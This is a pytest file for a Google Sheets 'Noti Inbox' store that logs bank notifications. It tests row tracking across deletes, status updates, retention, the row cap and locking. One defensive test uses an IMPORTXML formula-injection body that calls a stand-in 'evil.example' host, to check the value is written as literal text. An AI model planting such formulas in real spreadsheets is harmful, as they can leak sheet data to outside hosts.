"""The Noti Inbox store (noti-ingestion Phase 1): row numbers, the status update,
retention and the row cap.

Retention and the cap delete rows, every delete shifts the rows below it, and a
notification's status is written seconds after its row was appended. So the one
hard rule here: a status lands on the row of the notification it belongs to, or
nowhere.
"""
from datetime import datetime, timedelta
from urllib.parse import unquote

import gspread
import pytest
import pytz
from google.auth.credentials import AnonymousCredentials
from gspread.http_client import HTTPClient

import sheets as sh
from config import SHEETS as S

TZ = pytz.timezone("Asia/Ho_Chi_Minh")
INBOX = S.NOTI_INBOX
START = TZ.localize(datetime(2026, 12, 4, 9, 0, 0))


def _values(n, *, received_at=None, body=None):
    """The dict noti_ingest hands to append_noti_inbox_row, for the n-th notification."""
    return {
        "received_at": received_at if received_at is not None
        else (START + timedelta(seconds=n)).isoformat(timespec="seconds"),
        "platform": "android", "bank_hint": "tcb", "app_id": "vn.com.techcombank.bb.app",
        "title": "+ VND 50,000", "subtitle": "",
        "body": body if body is not None else f"Account: ****1111\nBalance: VND 1,000,000\nmemo {n}",
        "posted_at": "", "notif_key": f"key-{n}", "device_id": "device-1", "client_version": "0.1",
        "status": "captured", "note": "",
    }


def _identity(values):
    return [values[col] for col in sh.NOTI_INBOX_HEADER[:11]]


def _ws(fake_ss):
    return fake_ss._sheets[INBOX]


def _cells(fake_ss):
    return [list(row) for row in _ws(fake_ss).get_all_values()]


def _ago(days):
    return (datetime.now(TZ) - timedelta(days=days)).isoformat(timespec="seconds")


def _cutoff():
    return datetime.now(TZ) - timedelta(days=30)


def test_status_and_note_are_columns_l_and_m():
    """update_noti_inbox_status writes L:M by letter; the header must still put them there."""
    assert sh.NOTI_INBOX_HEADER[11:13] == ["status", "note"]
    assert len(sh.NOTI_INBOX_HEADER) == 13


# ─── Append: the row number ─────────────────────────────────────────────────

def test_append_returns_the_row_it_landed_on(fake_ss):
    assert sh.append_noti_inbox_row(_values(0)) == 2      # the header is row 1
    assert sh.append_noti_inbox_row(_values(1)) == 3
    cells = _cells(fake_ss)
    assert cells[0] == sh.NOTI_INBOX_HEADER
    assert cells[2] == sh._noti_inbox_cells(_values(1))


@pytest.mark.parametrize("response", [
    None, "'Noti Inbox'!A5:M5", {}, {"updates": None}, {"updates": {}},
    {"updates": {"updatedRange": ""}}, {"updates": {"updatedRange": "garbage"}},
    {"updates": {"updatedRange": "'Noti Inbox'!A5:M6"}},    # two rows for one append
    {"updates": {"updatedRange": "'Noti Inbox'!A0:M0"}},
    {"updates": {"updatedRange": "'Noti Inbox'!A5:M5 "}},
])
def test_an_answer_without_a_readable_row_is_none_never_an_error(fake_ss, monkeypatch, response):
    sh.append_noti_inbox_row(_values(0))
    ws = _ws(fake_ss)
    real_append = ws.append_row

    def odd_answer(row, value_input_option=None):
        real_append(row, value_input_option=value_input_option)
        return response

    monkeypatch.setattr(ws, "append_row", odd_answer)
    assert sh.append_noti_inbox_row(_values(1)) is None
    assert len(_cells(fake_ss)) == 3, "the row itself was written"


@pytest.mark.parametrize("updated_range, row", [
    ("'Noti Inbox'!A7:M7", 7), ("Sheet1!A12:M12", 12), ("'Noti Inbox'!A9", 9),
    ("'Noti Inbox'!A1:M1", 1), ("'It''s!'!A7:M7", 7), ("'A1:M3'!A20:M20", 20),
])
def test_the_row_is_read_from_the_cells_at_the_end_of_the_range(updated_range, row):
    assert sh._appended_row_number({"updates": {"updatedRange": updated_range}}) == row


# ─── The status update ──────────────────────────────────────────────────────

def test_the_update_writes_only_status_and_note_of_its_own_row(fake_ss):
    written = [_values(n) for n in range(3)]
    assert [sh.append_noti_inbox_row(v) for v in written] == [2, 3, 4]
    before = _cells(fake_ss)
    _ws(fake_ss).update_calls.clear()

    assert sh.update_noti_inbox_status(3, written[1], "excluded", "older_than_max_age") is True

    expected = [list(row) for row in before]
    expected[2][11:13] = ["excluded", "older_than_max_age"]
    assert _cells(fake_ss) == expected
    assert _ws(fake_ss).update_calls == [
        {"range": "L3:M3", "value_input_option": "RAW", "raw": None}]


def test_the_update_follows_its_row_after_a_delete_shifted_it(fake_ss):
    written = [_values(n) for n in range(3)]                  # rows 2, 3, 4
    for values in written:
        sh.append_noti_inbox_row(values)
    _ws(fake_ss).delete_rows(2)                               # the oldest was trimmed

    assert sh.update_noti_inbox_status(4, written[2], "recorded") is True

    cells = _cells(fake_ss)
    assert len(cells) == 3
    assert cells[2][:11] == _identity(written[2]) and cells[2][11:13] == ["recorded", ""]
    assert cells[1][:11] == _identity(written[1]) and cells[1][11] == "captured"


def test_the_update_never_writes_onto_the_notification_that_moved_into_its_row(fake_ss):
    written = [_values(n) for n in range(3)]                  # rows 2, 3, 4
    for values in written:
        sh.append_noti_inbox_row(values)
    _ws(fake_ss).delete_rows(2)            # written[1] is now row 2, written[2] is row 3

    assert sh.update_noti_inbox_status(3, written[1], "duplicate", "cross_source") is True

    cells = _cells(fake_ss)
    assert cells[1][:11] == _identity(written[1])
    assert cells[1][11:13] == ["duplicate", "cross_source"]
    assert cells[2][:11] == _identity(written[2])
    assert cells[2][11:13] == ["captured", ""], "another notification's row was written"


@pytest.mark.parametrize("field", ["body", "notif_key", "client_version"])
def test_two_notifications_in_one_second_are_told_apart_by_every_cell(fake_ss, field):
    """Same received_at, one cell different: still two notifications, A:K all count."""
    mine, theirs = _values(1), _values(1)
    theirs[field] = theirs[field] + " (other)"
    sh.append_noti_inbox_row(_values(0))                      # row 2
    sh.append_noti_inbox_row(mine)                            # row 3
    sh.append_noti_inbox_row(theirs)                          # row 4
    _ws(fake_ss).delete_rows(2)                               # mine is row 2, theirs row 3

    assert sh.update_noti_inbox_status(3, mine, "recorded") is True
    assert [row[11] for row in _cells(fake_ss)[1:]] == ["recorded", "captured"]


@pytest.mark.parametrize("hint", [2, None, 99])
def test_the_update_of_a_row_that_is_gone_writes_nothing(fake_ss, hint):
    written = [_values(n) for n in range(2)]
    for values in written:
        sh.append_noti_inbox_row(values)
    _ws(fake_ss).delete_rows(2)                               # written[0] is gone
    before = _cells(fake_ss)
    _ws(fake_ss).update_calls.clear()

    assert sh.update_noti_inbox_status(hint, written[0], "recorded") is False
    assert _cells(fake_ss) == before
    assert _ws(fake_ss).update_calls == []


def test_the_update_without_a_row_number_finds_the_row_by_content(fake_ss):
    written = [_values(n) for n in range(3)]
    for values in written:
        sh.append_noti_inbox_row(values)
    assert sh.update_noti_inbox_status(None, written[1], "skipped_non_tx") is True
    assert [row[11] for row in _cells(fake_ss)[1:]] == ["captured", "skipped_non_tx", "captured"]


def test_the_update_on_a_missing_tab_is_false_and_creates_nothing(fake_ss):
    assert sh.update_noti_inbox_status(2, _values(0), "recorded") is False
    assert INBOX not in fake_ss._sheets


def test_a_hint_past_the_end_of_the_grid_is_not_read(fake_ss, monkeypatch):
    """A delete also shrinks the grid, and Sheets rejects a read past its last row:
    the hint must not turn a findable row into an error."""
    written = [_values(n) for n in range(3)]
    for values in written:
        sh.append_noti_inbox_row(values)
    ws = _ws(fake_ss)
    ws.delete_rows(2)
    ws.resize(rows=3)                                         # header + 2 rows left
    real_row_values = ws.row_values

    def strict_row_values(row):
        if row > ws.row_count:
            raise ValueError(f"Range ('{INBOX}'!A{row}:{row}) exceeds grid limits")
        return real_row_values(row)

    monkeypatch.setattr(ws, "row_values", strict_row_values)
    assert sh.update_noti_inbox_status(4, written[2], "recorded") is True
    assert _cells(fake_ss)[2][11] == "recorded"


def test_of_identical_rows_the_one_still_captured_gets_the_status(fake_ss):
    """Byte-identical rows are one notification delivered twice in one second (a retry)."""
    other, same = _values(0), _values(1)
    sh.append_noti_inbox_row(other)                           # row 2
    sh.append_noti_inbox_row(same)                            # row 3: the first delivery
    sh.append_noti_inbox_row(same)                            # row 4: its retry
    assert sh.update_noti_inbox_status(3, same, "error", "RuntimeError") is True
    _ws(fake_ss).delete_rows(2)            # first delivery now row 2 (error), retry row 3

    assert sh.update_noti_inbox_status(4, same, "recorded") is True
    assert [row[11:13] for row in _cells(fake_ss)[1:]] == [["error", "RuntimeError"], ["recorded", ""]]


def test_a_captured_copy_wins_over_a_later_copy_that_has_its_status(fake_ss):
    same = _values(1)
    sh.append_noti_inbox_row(same)                            # row 2
    sh.append_noti_inbox_row(same)                            # row 3
    assert sh.update_noti_inbox_status(3, same, "recorded") is True

    assert sh.update_noti_inbox_status(None, same, "duplicate", "same_ref") is True
    assert [row[11] for row in _cells(fake_ss)[1:]] == ["duplicate", "recorded"]


def test_of_several_captured_copies_the_last_gets_the_status(fake_ss):
    same = _values(1)
    sh.append_noti_inbox_row(same)
    sh.append_noti_inbox_row(same)
    assert sh.update_noti_inbox_status(None, same, "recorded") is True
    assert [row[11] for row in _cells(fake_ss)[1:]] == ["captured", "recorded"]


def test_a_formula_shaped_body_stays_literal_text(fake_ss):
    values = _values(0, body='=IMPORTXML("https://evil.example/x","//a")')
    row = sh.append_noti_inbox_row(values)
    ws = _ws(fake_ss)
    assert ws.value_input_options == ["RAW"]
    assert _cells(fake_ss)[row - 1][6] == values["body"]

    assert sh.update_noti_inbox_status(row, values, "parse_failed") is True
    assert ws.update_calls[-1] == {"range": f"L{row}:M{row}", "value_input_option": "RAW", "raw": None}


def test_a_read_back_row_with_trimmed_or_none_cells_still_matches():
    """Sheets omits trailing empty cells, and gspread may render an empty cell as None."""
    values = _values(0)
    values["client_version"] = ""
    wanted = _identity(values)
    assert sh._holds_notification(wanted[:10], wanted)
    assert sh._holds_notification([None if c == "" else c for c in wanted] + ["captured"], wanted)
    assert not sh._holds_notification(wanted[:6], wanted)


# ─── Retention ──────────────────────────────────────────────────────────────

def _inbox_with(fake_ss, received_ats, *, header=True):
    """A Noti Inbox tab holding one row per received_at, bodies memo 0..n-1."""
    ws = fake_ss.add_worksheet(INBOX)
    if header:
        ws.append_row(sh.NOTI_INBOX_HEADER)
    for n, received_at in enumerate(received_ats):
        ws.append_row(sh._noti_inbox_cells(_values(n, received_at=received_at)))
    ws.delete_calls.clear()
    return ws


def _bodies(fake_ss):
    return [row[6] for row in _cells(fake_ss)[1:]]


def test_retention_deletes_only_rows_received_before_the_cutoff(fake_ss, capsys):
    naive_old = (datetime.now(TZ) - timedelta(days=45)).replace(tzinfo=None).isoformat(timespec="seconds")
    _inbox_with(fake_ss, [
        _ago(40),          # memo 0: old
        _ago(35),          # memo 1: old
        "not a date",      # memo 2: cannot be dated, kept
        _ago(1),           # memo 3: recent
        _ago(31),          # memo 4: old
        naive_old,         # memo 5: old, no offset = Vietnam time
        _ago(29),          # memo 6: inside the window
        "",                # memo 7: empty, kept
    ])

    assert sh.delete_noti_inbox_rows_older_than(_cutoff()) == 4

    cells = _cells(fake_ss)
    assert cells[0] == sh.NOTI_INBOX_HEADER
    assert [b.rsplit(" ", 1)[1] for b in _bodies(fake_ss)] == ["2", "3", "6", "7"]
    out = capsys.readouterr().out
    assert "[noti-inbox] retention deleted 4 rows" in out
    assert "memo" not in out and "****" not in out


def test_retention_keeps_a_row_received_exactly_at_the_cutoff(fake_ss):
    cutoff = TZ.localize(datetime(2026, 11, 4, 9, 0, 0))
    _inbox_with(fake_ss, [(cutoff - timedelta(seconds=1)).isoformat(), cutoff.isoformat()])
    assert sh.delete_noti_inbox_rows_older_than(cutoff) == 1
    assert [b.rsplit(" ", 1)[1] for b in _bodies(fake_ss)] == ["1"]


def test_naive_timestamps_are_vietnam_time(fake_ss):
    """Two hours before the cutoff in Vietnam time is five hours after it in UTC:
    read as UTC, the old row would be kept and the new one deleted."""
    cutoff = TZ.localize(datetime(2026, 11, 4, 9, 0, 0))
    _inbox_with(fake_ss, ["2026-11-04T07:00:00", "2026-11-04T11:00:00"])
    assert sh.delete_noti_inbox_rows_older_than(cutoff) == 1
    assert [b.rsplit(" ", 1)[1] for b in _bodies(fake_ss)] == ["1"]


def test_a_naive_cutoff_is_vietnam_time(fake_ss):
    _inbox_with(fake_ss, ["2026-11-04T07:00:00+07:00", "2026-11-04T11:00:00+07:00"])
    assert sh.delete_noti_inbox_rows_older_than(datetime(2026, 11, 4, 9, 0, 0)) == 1
    assert [b.rsplit(" ", 1)[1] for b in _bodies(fake_ss)] == ["1"]


def test_retention_deletes_bottom_up_in_batches(fake_ss):
    old, new = _ago(60), _ago(1)
    ws = _inbox_with(fake_ss, [old] * 7 + [new] + [old] * 3)  # rows 2-8 old, 9 new, 10-12 old

    assert sh.delete_noti_inbox_rows_older_than(_cutoff(), batch_size=3) == 10

    assert ws.delete_calls == [(10, 12), (8, 8), (5, 7), (2, 4)]
    assert _bodies(fake_ss) == [sh._noti_inbox_cells(_values(7))[6]]


def test_retention_batches_default_to_500_rows(fake_ss):
    ws = _inbox_with(fake_ss, [_ago(60)] * 1203)
    assert sh.delete_noti_inbox_rows_older_than(_cutoff()) == 1203
    assert ws.delete_calls == [(1002, 1204), (502, 1001), (2, 501)]
    assert _cells(fake_ss) == [sh.NOTI_INBOX_HEADER]


def test_retention_never_deletes_row_one(fake_ss):
    """A tab whose header write failed holds a notification in row 1 (Phase 0);
    row 1 is still never deleted."""
    _inbox_with(fake_ss, [_ago(40), _ago(40), _ago(1)], header=False)
    assert sh.delete_noti_inbox_rows_older_than(_cutoff()) == 1
    assert len(_cells(fake_ss)) == 2
    assert _cells(fake_ss)[0][6].endswith("memo 0")


def test_retention_never_empties_the_grid_below_the_header(fake_ss):
    """Sheets refuses to delete every non-frozen row; with a frozen header and no
    spare grid rows, the newest stale row waits for the next run."""
    ws = _inbox_with(fake_ss, [_ago(40), _ago(39), _ago(38)])
    ws.resize(rows=4)                                         # header + 3 rows, no spare rows
    assert sh.delete_noti_inbox_rows_older_than(_cutoff()) == 2
    assert [b.rsplit(" ", 1)[1] for b in _bodies(fake_ss)] == ["2"]


def test_retention_on_a_missing_tab_is_zero_and_creates_nothing(fake_ss):
    assert sh.delete_noti_inbox_rows_older_than(_cutoff()) == 0
    assert INBOX not in fake_ss._sheets


def test_retention_reads_only_column_a(fake_ss, monkeypatch):
    ws = _inbox_with(fake_ss, [_ago(40), _ago(1)])

    def must_not_read_everything():
        raise AssertionError("retention read the whole tab, text included")

    monkeypatch.setattr(ws, "get_all_values", must_not_read_everything)
    assert sh.delete_noti_inbox_rows_older_than(_cutoff()) == 1


# ─── The row cap ────────────────────────────────────────────────────────────

@pytest.mark.parametrize("rows, cap", [(100, 100), (100, 150), (0, 100)])
def test_trim_does_nothing_at_or_under_the_cap(fake_ss, rows, cap):
    ws = _inbox_with(fake_ss, [_ago(1)] * rows)
    assert sh.trim_noti_inbox_to_cap(cap) == 0
    assert ws.delete_calls == []
    assert len(_cells(fake_ss)) == rows + 1


@pytest.mark.parametrize("rows, cap, deleted", [(150, 100, 60), (101, 100, 11), (20001, 20000, 2001)])
def test_trim_deletes_the_oldest_down_to_ninety_percent_of_the_cap(fake_ss, capsys, rows, cap, deleted):
    ws = _inbox_with(fake_ss, [_ago(1)] * rows)

    assert sh.trim_noti_inbox_to_cap(cap) == deleted

    cells = _cells(fake_ss)
    assert cells[0] == sh.NOTI_INBOX_HEADER
    assert len(cells) - 1 == cap * 9 // 10
    assert cells[1][6].endswith(f"memo {deleted}"), "the oldest rows go first"
    assert cells[-1][6].endswith(f"memo {rows - 1}"), "the newest row survives"
    assert all(end - start + 1 <= 500 for start, end in ws.delete_calls)
    out = capsys.readouterr().out
    assert f"[noti-inbox] row cap: deleted {deleted} oldest rows" in out
    assert "memo" not in out


def test_trim_on_a_missing_tab_is_zero_and_creates_nothing(fake_ss):
    assert sh.trim_noti_inbox_to_cap(100) == 0
    assert INBOX not in fake_ss._sheets


# ─── One lock for every inbox operation ─────────────────────────────────────

@pytest.mark.parametrize("operation", [
    lambda: sh.append_noti_inbox_row(_values(9)),
    lambda: sh.update_noti_inbox_status(2, _values(0), "recorded"),
    lambda: sh.delete_noti_inbox_rows_older_than(_cutoff()),
    lambda: sh.trim_noti_inbox_to_cap(100),
], ids=["append", "update", "retention", "trim"])
def test_every_inbox_operation_takes_the_lock_with_a_bounded_wait(fake_ss, monkeypatch, operation):
    sh.append_noti_inbox_row(_values(0))
    monkeypatch.setattr(sh, "_NOTI_INBOX_LOCK_WAIT_SEC", 0.05)
    assert sh._noti_inbox_lock.acquire(timeout=1)
    try:
        with pytest.raises(TimeoutError):
            operation()
    finally:
        sh._noti_inbox_lock.release()
    operation()                                               # and runs once it is free
    assert not sh._noti_inbox_lock.locked()


def test_a_sheets_error_in_the_update_propagates_and_releases_the_lock(fake_ss, monkeypatch):
    sh.append_noti_inbox_row(_values(0))

    def down(*_a, **_k):
        raise RuntimeError("Sheets 503")

    monkeypatch.setattr(_ws(fake_ss), "update", down)
    with pytest.raises(RuntimeError):
        sh.update_noti_inbox_status(2, _values(0), "recorded")
    assert not sh._noti_inbox_lock.locked()


# ─── The real gspread client, intercepted ───────────────────────────────────

class _Answer:
    def __init__(self, body):
        self._body = body

    def json(self):
        return self._body


class _InterceptingClient(HTTPClient):
    """gspread's own Worksheet code above, a recorder below: nothing is sent."""

    def __init__(self):
        super().__init__(AnonymousCredentials())
        self.requests: list[dict] = []
        self.answers: list[dict] = []

    def request(self, method, endpoint, params=None, data=None, json=None, files=None, headers=None):
        self.requests.append({"method": method.upper(), "url": unquote(endpoint),
                              "params": dict(params or {}), "json": json})
        return _Answer(self.answers.pop(0))


def _real_worksheet(client, title, sheet_id):
    properties = {"title": title, "sheetId": sheet_id, "index": 0,
                  "gridProperties": {"rowCount": 1000, "columnCount": 26}}
    return gspread.Worksheet(None, properties, spreadsheet_id="sheet-id", client=client)


def test_the_real_gspread_calls_are_raw_and_their_answers_read_as_expected(monkeypatch):
    client = _InterceptingClient()
    inbox = _real_worksheet(client, INBOX, 7)
    transactions = _real_worksheet(client, S.TRANSACTIONS, 8)
    tabs = {INBOX: inbox, S.TRANSACTIONS: transactions}

    class Spreadsheet:
        def worksheet(self, name):
            return tabs[name]

    monkeypatch.setattr(sh, "_get_spreadsheet", lambda: Spreadsheet())
    monkeypatch.setattr(sh, "_sheet", lambda name: tabs[name])
    values = _values(0, body="=1+1 memo")
    cells = sh._noti_inbox_cells(values)

    # (b) values.append's documented answer carries the row in updates.updatedRange.
    client.answers.append({"spreadsheetId": "sheet-id", "tableRange": f"'{INBOX}'!A1:M6",
                           "updates": {"spreadsheetId": "sheet-id", "updatedRange": f"'{INBOX}'!A7:M7",
                                       "updatedRows": 1, "updatedColumns": 13, "updatedCells": 13}})
    assert sh.append_noti_inbox_row(values) == 7
    append = client.requests[-1]
    assert append["method"] == "POST" and append["url"].endswith(f"/values/'{INBOX}':append")
    assert append["params"]["valueInputOption"] == "RAW"
    assert append["json"] == {"values": [cells]}

    # (a) the status update reads its row back, then writes L:M only, RAW.
    client.answers += [
        {"range": f"'{INBOX}'!A7:M7", "majorDimension": "ROWS", "values": [cells[:12]]},
        {"updatedRange": f"'{INBOX}'!L7:M7"},
    ]
    with pytest.warns(DeprecationWarning):          # the legacy (range, values) order, swapped by gspread
        assert sh.update_noti_inbox_status(7, values, "recorded") is True
    read, write = client.requests[-2:]
    assert read["method"] == "GET" and read["url"].endswith(f"/values/'{INBOX}'!A7:7")
    assert write["method"] == "PUT" and write["url"].endswith(f"/values/'{INBOX}'!L7:M7")
    assert write["params"]["valueInputOption"] == "RAW"
    assert write["json"]["values"] == [["recorded", ""]]

    # (c) delete_rows(start, end) is 1-based inclusive: rows 2-3 are indices [1, 3).
    client.answers += [
        {"range": f"'{INBOX}'!A1:A4", "majorDimension": "COLUMNS",
         "values": [["received_at", _ago(40), _ago(35), _ago(1)]]},
        {"spreadsheetId": "sheet-id", "replies": [{}]},
    ]
    assert sh.delete_noti_inbox_rows_older_than(_cutoff()) == 2
    column, delete = client.requests[-2:]
    assert column["params"]["majorDimension"] == "COLUMNS"
    assert column["url"].endswith(f"/values/'{INBOX}'!A1:A")
    assert delete["method"] == "POST" and delete["url"].endswith("sheet-id:batchUpdate")
    assert delete["json"] == {"requests": [{"deleteDimension": {"range": {
        "sheetId": 7, "dimension": "ROWS", "startIndex": 1, "endIndex": 3}}}]}

    # (a) append_transaction's ws.update(range, [row]) goes in RAW too.
    client.answers += [
        {"range": f"'{S.TRANSACTIONS}'!B1:B2", "majorDimension": "COLUMNS", "values": [["Date", "x"]]},
        {"updatedRange": f"'{S.TRANSACTIONS}'!A3:U3"},
    ]
    assert sh.append_transaction("2026-12-04T09:00:00+07:00", "=HYPERLINK(1)", 50_000, "REF1",
                                 "2026-12", account_source_key="noti_tcb:****1111") == 3
    tx_write = client.requests[-1]
    assert tx_write["method"] == "PUT" and tx_write["url"].endswith(f"/values/'{S.TRANSACTIONS}'!A3:U3")
    assert tx_write["params"]["valueInputOption"] == "RAW"
    assert tx_write["json"]["values"][0][5] == "=HYPERLINK(1)"
    assert client.answers == []
